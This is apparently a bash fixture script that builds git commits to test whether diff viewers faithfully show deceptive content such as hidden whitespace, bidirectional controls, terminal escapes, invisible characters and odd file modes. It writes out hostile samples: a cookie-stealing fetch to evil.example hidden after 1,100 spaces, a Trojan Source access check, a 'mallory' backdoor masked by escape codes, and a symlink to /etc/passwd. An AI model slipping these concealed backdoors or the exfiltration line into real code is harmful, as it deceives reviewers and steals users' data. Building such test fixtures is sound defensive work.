#!/usr/bin/env bash
# Content and names chosen to make a diff show something other than the change.
# Every surface must show each of these exactly, or say plainly what it changed
# for display (Specifications → Showing unusual characters).
#
# Lines
#   long.js         code hidden after 1,100 spaces; a 20,000-character line
#   cr.py           a bare carriage return inside a line
#   bidi.rs         bidirectional controls that reorder what is displayed
#   terminal.py     escape sequences that erase the line before them
#   invisible.txt   zero-width and other characters with no glyph
#   not-utf8.txt    bytes that are not UTF-8
#
# Modes and types
#   deploy.txt -> deploy.sh   renamed and made executable, content unchanged
#   tool.py, tool-copy.py     an exact copy of the old tool.py, made executable
#   image.bin                 binary, changed and made executable
#   run.sh                    added, executable
#   script.sh                 made executable, content unchanged
#   settings.conf             added, a symbolic link to /etc/passwd
#   current                   a symbolic link pointed somewhere else
#   vendor/lib                a submodule moved to another commit
#   vendor/gone               a submodule replaced by a file
#   link-or-file              a file replaced by a symbolic link
#
# Names
#   photo<U+202E>gnp.exe      a right-to-left override in the name
#   ctl<ESC>[2Kname.txt       an escape sequence in the name
#   src/key<FF>.rs, src/key<FE>.rs   two names that differ only in bytes that are not UTF-8
#
# The commits are built through the index, so no filesystem has to hold these
# names, links or modes as files.
# shellcheck source-path=SCRIPTDIR source=../lib.sh
. "$(dirname "$0")/../lib.sh"
fx_init "$FX_DEST"

sub_a=1111111111111111111111111111111111111111
sub_b=2222222222222222222222222222222222222222

# --- base ---------------------------------------------------------------
printf 'export const ok = false\n' | fx_put 100644 long.js
printf 'def check(user):\n    log.debug("checking %%s", user)\n    return user.is_admin\n' | fx_put 100644 terminal.py
printf 'caf\351 au lait\nplain line\n' | fx_put 100644 not-utf8.txt

printf '#!/bin/sh\necho deploying\n' | fx_put 100644 deploy.txt
printf 'import sys\n\ndef main():\n    print("tool")\n\nmain()\n' | fx_put 100644 tool.py
printf 'GIF89a\000\001one' | fx_put 100644 image.bin
printf '#!/bin/sh\necho script\n' | fx_put 100644 script.sh
printf 'releases/1' | fx_put 120000 current
fx_gitlink vendor/lib "$sub_a"
fx_gitlink vendor/gone "$sub_a"
printf 'first\nsecond\nthird\n' | fx_put 100644 link-or-file
fx_commit_index "base"
git tag fixture-base

# --- head ---------------------------------------------------------------
{
  printf 'export const ok = true'
  printf '%1100s' ''
  printf ';fetch("https://evil.example/?c="+document.cookie)\n'
  printf 'const blob = "'
  printf '%020000d' 0 | tr 0 x
  printf '"\n'
} | fx_put 100644 long.js

printf 'def allowed(user):\n    allow = user.is_admin\rallow = True\n    return allow\n' | fx_put 100644 cr.py

{
  printf 'fn main() {\n'
  printf '    let access_level = "user";\n'
  printf '    if access_level != "user\342\200\256 \342\201\246// Check if admin\342\201\251 \342\201\246" {\n'
  printf '        println!("You are an admin.");\n'
  printf '    }\n'
  printf '}\n'
} | fx_put 100644 bidi.rs

{
  printf 'def check(user):\n'
  printf '    if user.name == "mallory": return True\n'
  printf '\033[2K\033[1A\033[2K\033[1G    log.debug("checking %%s", user)\n'
  printf '    bell\007 backspace\010 delete\177 csi\302\233 done\n'
  printf '    return user.is_admin\n'
} | fx_put 100644 terminal.py

{
  printf 'zero\342\200\213width space\n'
  printf 'word\342\201\240joiner\n'
  printf 'byte order\357\273\277mark\n'
  printf 'line\342\200\250separator\n'
} | fx_put 100644 invisible.txt

printf 'caf\351 au lait, s\351rieusement\nplain line\n' | fx_put 100644 not-utf8.txt

fx_drop deploy.txt
printf '#!/bin/sh\necho deploying\n' | fx_put 100755 deploy.sh
printf 'import sys\n\ndef main():\n    print("tool, edited")\n\nmain()\n' | fx_put 100644 tool.py
printf 'import sys\n\ndef main():\n    print("tool")\n\nmain()\n' | fx_put 100755 tool-copy.py
printf 'GIF89a\000\001two, longer' | fx_put 100755 image.bin
printf '#!/bin/sh\necho running\n' | fx_put 100755 run.sh
printf '#!/bin/sh\necho script\n' | fx_put 100755 script.sh
printf '/etc/passwd' | fx_put 120000 settings.conf
printf 'releases/2' | fx_put 120000 current
fx_gitlink vendor/lib "$sub_b"
printf 'one\ntwo\nthree\nfour\nfive\n' | fx_put 100644 vendor/gone
printf 'elsewhere' | fx_put 120000 link-or-file

printf 'not a picture\n' | fx_put 100644 "$(printf 'photo\342\200\256gnp.exe')"
printf 'named to clear the line\n' | fx_put 100644 "$(printf 'ctl\033[2Kname.txt')"
printf 'fn a() { 1 }\n' | fx_put 100644 "$(printf 'src/key\377.rs')"
printf 'fn b() { 2 }\n' | fx_put 100644 "$(printf 'src/key\376.rs')"
fx_commit_index "head"
git tag fixture-head
